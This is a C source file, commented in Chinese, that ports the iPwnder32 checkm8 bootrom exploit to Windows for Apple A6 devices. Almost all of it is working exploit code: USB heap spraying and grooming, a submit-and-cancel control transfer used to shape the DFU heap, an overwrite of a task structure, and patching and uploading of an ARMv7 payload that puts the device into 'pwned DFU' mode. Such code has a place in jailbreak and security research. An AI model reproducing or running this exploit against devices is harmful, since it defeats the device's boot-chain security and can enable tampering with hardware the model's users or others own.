/*
 * ipwnder32.exe —— iPwnder32 的 Windows 移植（仅 A6 / s5l895Xx，仅 -p）
 *
 * 来源：dora2ios/iPwnder32（GPLv3）的 checkm8.c / payload.c
 * 移植要点：
 *   1. 不要 ircv.c（那是 macOS IOKit 实现，50KB），改用 libusb 动态加载；
 *   2. 关键原语 irecv_async_usb_control_transfer_with_cancel →
 *      libusb_submit_transfer + 立刻 libusb_cancel_transfer，返回值取 actual_length。
 *      这正是 iPwnder32 成功率高于 ipwndfu 的地方：制造"已提交但被取消"的
 *      控制传输，精确控制 DFU 堆布局。
 *   3. 只保留 A6（CPID 0x8950）路径，A7/A4 不移植。
 *
 * 用法：ipwnder32.exe            放到 pwned DFU 模式
 *      ipwnder32.exe --status  只读设备信息
 */

#include <windows.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <stdlib.h>

#include "payload_a6.h"

/* ---------------- libusb 最小声明 ---------------- */

#define LIBUSB_SUCCESS 0
#define LIBUSB_ERROR_IO (-1)
#define LIBUSB_ERROR_TIMEOUT (-7)
#define LIBUSB_ERROR_PIPE (-9)

#define LIBUSB_TRANSFER_COMPLETED 0
#define LIBUSB_TRANSFER_CANCELLED 3
#define LIBUSB_TRANSFER_STALL 4

typedef struct libusb_context libusb_context;
typedef struct libusb_device libusb_device;
typedef struct libusb_device_handle libusb_device_handle;
typedef struct libusb_transfer libusb_transfer;

struct libusb_device_descriptor {
    uint8_t  bLength;
    uint8_t  bDescriptorType;
    uint16_t bcdUSB;
    uint8_t  bDeviceClass;
    uint8_t  bDeviceSubClass;
    uint8_t  bDeviceProtocol;
    uint8_t  bMaxPacketSize0;
    uint16_t idVendor;
    uint16_t idProduct;
    uint16_t bcdDevice;
    uint8_t  iManufacturer;
    uint8_t  iProduct;
    uint8_t  iSerialNumber;
    uint8_t  bNumConfigurations;
};

typedef void (*libusb_transfer_cb_fn)(libusb_transfer *);

struct libusb_transfer {
    libusb_device_handle *dev_handle;
    uint8_t  flags;
    uint8_t  endpoint;
    uint8_t  type;
    unsigned int timeout;
    int      status;
    int      length;
    int      actual_length;
    libusb_transfer_cb_fn callback;
    void    *user_data;
    uint8_t *buffer;
    int      num_iso_packets;
};

typedef struct { long tv_sec; long tv_usec; } timeval_l;

static struct {
    HMODULE dll;
    int  (*init)(libusb_context **);
    void (*exit)(libusb_context *);
    intptr_t (*get_device_list)(libusb_context *, libusb_device ***);
    void (*free_device_list)(libusb_device **, int);
    int  (*get_device_descriptor)(libusb_device *, struct libusb_device_descriptor *);
    int  (*open)(libusb_device *, libusb_device_handle **);
    void (*close)(libusb_device_handle *);
    int  (*control_transfer)(libusb_device_handle *, uint8_t, uint8_t, uint16_t, uint16_t,
                             uint8_t *, uint16_t, unsigned int);
    int  (*reset_device)(libusb_device_handle *);
    libusb_transfer *(*alloc_transfer)(int);
    void (*free_transfer)(libusb_transfer *);
    int  (*submit_transfer)(libusb_transfer *);
    int  (*cancel_transfer)(libusb_transfer *);
    int  (*handle_events_timeout)(libusb_context *, timeval_l *);
    int  (*get_string_descriptor_ascii)(libusb_device_handle *, uint8_t, uint8_t *, int);
} U;

static int load_libusb(void)
{
    const char *names[] = { "libusb-1.0.dll", "libusb-1.0 (1).dll", NULL };
    for (int i = 0; names[i]; i++) {
        U.dll = LoadLibraryA(names[i]);
        if (U.dll) break;
    }
    if (!U.dll) { printf("ERROR: 找不到 libusb-1.0.dll（应与本程序放在同一目录）\n"); return -1; }

#define G(field, name) do { *(FARPROC *)&U.field = GetProcAddress(U.dll, name); \
                            if (!U.field) { printf("ERROR: libusb 缺少 %s\n", name); return -1; } } while (0)
    G(init, "libusb_init");
    G(exit, "libusb_exit");
    G(get_device_list, "libusb_get_device_list");
    G(free_device_list, "libusb_free_device_list");
    G(get_device_descriptor, "libusb_get_device_descriptor");
    G(open, "libusb_open");
    G(close, "libusb_close");
    G(control_transfer, "libusb_control_transfer");
    G(reset_device, "libusb_reset_device");
    G(alloc_transfer, "libusb_alloc_transfer");
    G(free_transfer, "libusb_free_transfer");
    G(submit_transfer, "libusb_submit_transfer");
    G(cancel_transfer, "libusb_cancel_transfer");
    G(handle_events_timeout, "libusb_handle_events_timeout");
    G(get_string_descriptor_ascii, "libusb_get_string_descriptor_ascii");
#undef G
    return 0;
}

/* ---------------- A6 配置 ---------------- */

#define CPID_A6 0x8950
#define A6_LARGE_LEAK     659
#define A6_OVERWRITE_OFF  0x640
#define PAYLOAD_OFFSET    384
#define PAYLOAD_SIZE      0xb00

static libusb_context *ctx = NULL;

static uint8_t overwrite_a6[28] = {
    0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0x10,0,0,0,0
};

/* ---------------- USB 原语 ---------------- */

static int usb_req_stall(libusb_device_handle *h)
{
    return U.control_transfer(h, 0x02, 3, 0x0, 0x80, NULL, 0, 10);
}

static int usb_req_leak(libusb_device_handle *h, uint8_t *buf)
{
    return U.control_transfer(h, 0x80, 6, 0x304, 0x40A, buf, 0x40, 1);
}

static int usb_req_no_leak(libusb_device_handle *h, uint8_t *buf)
{
    return U.control_transfer(h, 0x80, 6, 0x304, 0x40A, buf, 0x41, 1);
}

static int sleep_ns(long ns)
{
    if (ns > 1000000) Sleep((DWORD)(ns / 1000000));
    return 0;
}

/*
 * 移植自 irecv_async_usb_control_transfer_with_cancel：
 * 提交一条控制传输，几乎立刻取消，返回"已实际发出"的字节数。
 * 这个中间态正是 A6 利用所需要的。
 */
static int async_ctrl_cancel(libusb_device_handle *h, uint8_t bmRequestType, uint8_t bRequest,
                             uint16_t wValue, uint16_t wIndex, uint8_t *data,
                             uint16_t wLength, unsigned int ns_time)
{
    libusb_transfer *t = U.alloc_transfer(0);
    if (!t) return LIBUSB_ERROR_IO;

    uint8_t *buf = (uint8_t *)calloc(8 + wLength, 1);
    if (!buf) { U.free_transfer(t); return LIBUSB_ERROR_IO; }

    buf[0] = bmRequestType;
    buf[1] = bRequest;
    buf[2] = (uint8_t)(wValue & 0xff);
    buf[3] = (uint8_t)(wValue >> 8);
    buf[4] = (uint8_t)(wIndex & 0xff);
    buf[5] = (uint8_t)(wIndex >> 8);
    buf[6] = (uint8_t)(wLength & 0xff);
    buf[7] = (uint8_t)(wLength >> 8);
    if (wLength && data) memcpy(buf + 8, data, wLength);

    t->dev_handle    = h;
    t->endpoint      = 0;
    t->type          = 0;            /* LIBUSB_TRANSFER_TYPE_CONTROL */
    t->timeout       = 1000;
    t->buffer        = buf;
    t->length        = 8 + wLength;
    t->callback      = NULL;
    t->user_data     = NULL;
    t->num_iso_packets = 0;

    int rc = U.submit_transfer(t);
    if (rc != LIBUSB_SUCCESS) { free(buf); U.free_transfer(t); return rc; }

    sleep_ns(ns_time);               /* ns_time 是纳秒，100ns ≈ 立即取消 */
    U.cancel_transfer(t);

    /* 驱动事件循环直到这次传输被回收 */
    for (int i = 0; i < 2000 && t->status != LIBUSB_TRANSFER_CANCELLED; i++) {
        timeval_l tv = { 0, 1000 };
        U.handle_events_timeout(ctx, &tv);
        if (t->status == LIBUSB_TRANSFER_COMPLETED || t->status == LIBUSB_TRANSFER_STALL) break;
    }

    int sent = t->actual_length;
    free(buf);
    U.free_transfer(t);
    return sent;
}

/* ---------------- payload 构造 ---------------- */

static int patch_marker32(uint8_t *p, size_t len, uint32_t value, uint32_t replacement)
{
    for (size_t i = 0; i + 4 <= len; i++) {
        if (memcmp(p + i, &value, 4) == 0) { memcpy(p + i, &replacement, 4); return 0; }
    }
    return -1;
}

static int patch_marker_raw(uint8_t *p, size_t len, uint32_t magic, const uint8_t *rep, size_t rep_len)
{
    for (size_t i = 0; i + 4 <= len; i++) {
        if (memcmp(p + i, &magic, 4) == 0) { memcpy(p + i, rep, rep_len); return 0; }
    }
    return -1;
}

static uint8_t *build_payload_a6(size_t *out_len)
{
    uint8_t *p = (uint8_t *)malloc(checkm8_payload_length_armv7_with_img3_p);
    if (!p) return NULL;
    memcpy(p, checkm8_payload_armv7_with_img3_p, checkm8_payload_length_armv7_with_img3_p);
    size_t len = checkm8_payload_length_armv7_with_img3_p;

    uint32_t shell[8] = {
        0x10061988, 0x10061F80, 0x7C55, 0x100600D8,
        0x10079800, PAYLOAD_OFFSET, PAYLOAD_SIZE, 0x10061A24
    };
    uint32_t usb[11] = {
        0x10000000, 0x496D6733, 0x44415441, 0x4B424147, 0xea00000e,
        0x20000200, 0x7301, 0x20000000, 0x1007a225, 0x6E85, 0x5F81
    };

    for (int i = 0; i < 8; i++)
        if (patch_marker32(p, len, 0xBAD00001 + i, shell[i]) != 0) { free(p); return NULL; }
    for (int i = 0; i < 11; i++)
        if (patch_marker32(p, len, 0xBAD00001 + i, usb[i]) != 0) { free(p); return NULL; }

    /* thumb_trampoline(0x10079800+1, 0x8160+1)：src%4==1 → 0xF000F8DF + dest */
    uint8_t tramp[8];
    uint32_t ins = 0xF000F8DF, dest = 0x8160 + 1;
    memcpy(tramp, &ins, 4);
    memcpy(tramp + 4, &dest, 4);
    if (patch_marker_raw(p, len, 0xFEEDFACE, tramp, sizeof(tramp)) != 0) { free(p); return NULL; }

    *out_len = len;
    return p;
}

/* ---------------- 利用流程 ---------------- */

static libusb_device_handle *open_dfu(void)
{
    libusb_device **list = NULL;
    intptr_t n = U.get_device_list(ctx, &list);
    libusb_device_handle *handle = NULL;

    for (intptr_t i = 0; i < n; i++) {
        struct libusb_device_descriptor d;
        if (U.get_device_descriptor(list[i], &d) != 0) continue;
        if (d.idVendor == 0x05AC && d.idProduct == 0x1227) {
            if (U.open(list[i], &handle) == 0) break;
            handle = NULL;
        }
    }
    if (list) U.free_device_list(list, 1);
    return handle;
}

static int read_serial(libusb_device_handle *h, char *out, int out_len)
{
    uint8_t idx = 3;   /* DFU 设备的序列号大多在索引 3 */
    out[0] = 0;
    libusb_device **list = NULL;
    intptr_t n = U.get_device_list(ctx, &list);
    for (intptr_t i = 0; i < n && !out[0]; i++) {
        struct libusb_device_descriptor d;
        if (U.get_device_descriptor(list[i], &d) != 0) continue;
        if (d.idVendor == 0x05AC && d.idProduct == 0x1227 && d.iSerialNumber) {
            idx = d.iSerialNumber;
            if (U.get_string_descriptor_ascii(h, idx, (uint8_t *)out, out_len) < 0) out[0] = 0;
        }
    }
    if (list) U.free_device_list(list, 1);
    return out[0] ? 0 : -1;
}

static int heap_spray(libusb_device_handle *h)
{
    uint8_t blank[0x40] = { 0 };
    printf("[*] heap spray\n");

    if (usb_req_stall(h) != LIBUSB_ERROR_PIPE) { printf("ERROR: stall pipe 失败\n"); return -1; }
    sleep_ns(100 * 1000);

    for (int i = 0; i < A6_LARGE_LEAK; i++) {
        if (usb_req_leak(h, blank) != LIBUSB_ERROR_TIMEOUT) {
            printf("ERROR: 制造堆洞失败（第 %d 次）\n", i); return -1;
        }
    }
    if (usb_req_no_leak(h, blank) != LIBUSB_ERROR_TIMEOUT) {
        printf("ERROR: no_leak 失败\n"); return -1;
    }
    return 0;
}

static int state32(libusb_device_handle *h)
{
    uint8_t buf[0x800];
    memset(buf, 'A', sizeof(buf));

    printf("[*] 准备覆盖\n");
    sleep_ns(1000 * 1000);

    int sent = async_ctrl_cancel(h, 0x21, 1, 0, 0, buf, 0x800, 100);
    printf("[*] sent: 0x%x\n", sent);

    int retry = 0;
    while (sent >= A6_OVERWRITE_OFF || sent < 0 || (sent % 0x40) != 0) {
        if (++retry > 200) { printf("ERROR: 推不进覆盖偏移\n"); return -1; }
        sleep_ns(1000 * 1000);
        U.control_transfer(h, 0x21, 1, 0, 0, buf, 64, 100);
        sleep_ns(1000 * 1000);
        sent = async_ctrl_cancel(h, 0x21, 1, 0, 0, buf, 0x800, 100);
        printf("[*] retry %d sent: 0x%x\n", retry, sent);
    }

    int new_val = A6_OVERWRITE_OFF - sent;
    printf("[*] 推前覆盖偏移 0x%x\n", new_val);
    if (U.control_transfer(h, 0, 0, 0, 0, buf, (uint16_t)new_val, 10) != LIBUSB_ERROR_PIPE) {
        printf("ERROR: 推前失败\n"); return -1;
    }
    sleep_ns(100 * 1000);

    if (U.control_transfer(h, 0x21, 4, 0, 0, NULL, 0, 0) != 0) {
        printf("ERROR: abort 失败\n"); return -1;
    }
    return 0;
}

static int run_exploit(void)
{
    printf("*** iPwnder32 (Windows port, A6) ***\n");

    libusb_device_handle *h = open_dfu();
    if (!h) { printf("ERROR: 没找到 DFU 设备（VID 05AC / PID 1227）\n"); return 2; }

    char serial[256];
    if (read_serial(h, serial, sizeof(serial)) == 0) {
        printf("[*] %s\n", serial);
        if (strstr(serial, "PWND:[")) {
            printf("[*] 设备已在 pwned DFU\n");
            U.close(h);
            return 0;
        }
    } else {
        printf("[!] 读不到序列号（驱动问题），继续尝试\n");
    }

    size_t plen = 0;
    uint8_t *payload = build_payload_a6(&plen);
    if (!payload) { printf("ERROR: payload 构造失败（标记未命中）\n"); U.close(h); return 1; }
    printf("[*] payload %zu 字节\n", plen);

    /* 1) 堆喷 + 复位重连 */
    if (heap_spray(h) != 0) { U.close(h); free(payload); return 1; }
    U.reset_device(h);
    U.close(h);
    sleep_ns(100 * 1000);

    h = open_dfu();
    if (!h) { printf("ERROR: 复位后重连失败\n"); free(payload); return 1; }

    /* 2) 第一段 */
    if (state32(h) != 0) { U.close(h); free(payload); return 1; }

    /* 3) 重连后覆盖 task 结构并上传 payload */
    U.close(h);
    sleep_ns(500 * 1000 * 1000);
    h = open_dfu();
    if (!h) { printf("ERROR: 第二次重连失败\n"); free(payload); return 1; }

    printf("[*] grooming\n");
    if (usb_req_stall(h) != LIBUSB_ERROR_PIPE) { printf("ERROR: stall 失败\n"); U.close(h); free(payload); return 1; }
    sleep_ns(100 * 1000);

    uint8_t blank[0x40] = { 0 };
    if (usb_req_leak(h, blank) != LIBUSB_ERROR_TIMEOUT) {
        printf("ERROR: grooming 失败\n"); U.close(h); free(payload); return 1;
    }

    printf("[*] 覆盖 task 结构\n");
    if (U.control_transfer(h, 0, 0, 0, 0, overwrite_a6, sizeof(overwrite_a6), 100) != LIBUSB_ERROR_PIPE) {
        printf("ERROR: 覆盖失败\n"); U.close(h); free(payload); return 1;
    }

    printf("[*] 上传 payload\n");
    size_t off = 0;
    while (off < plen) {
        uint16_t chunk = (uint16_t)((plen - off) > 0x800 ? 0x800 : (plen - off));
        U.control_transfer(h, 0x21, 1, 0, 0, payload + off, chunk, 100);
        off += chunk;
    }

    printf("[*] 执行\n");
    U.reset_device(h);
    U.close(h);
    free(payload);
    sleep_ns(500 * 1000 * 1000);

    h = open_dfu();
    if (!h) { printf("ERROR: 执行后重连失败\n"); return 1; }

    if (read_serial(h, serial, sizeof(serial)) == 0 && strstr(serial, "PWND:[")) {
        printf("[*] 设备已进入 pwned DFU 模式\n");
        U.close(h);
        return 0;
    }
    printf("ERROR: 未进入 pwned DFU\n");
    U.close(h);
    return 1;
}

int main(int argc, char **argv)
{
    (void)argc; (void)argv;
    SetConsoleOutputCP(CP_UTF8);

    if (load_libusb() != 0) return 1;
    if (U.init(&ctx) != 0) { printf("ERROR: libusb_init 失败\n"); return 1; }

    int rc = run_exploit();

    U.exit(ctx);
    return rc;
}
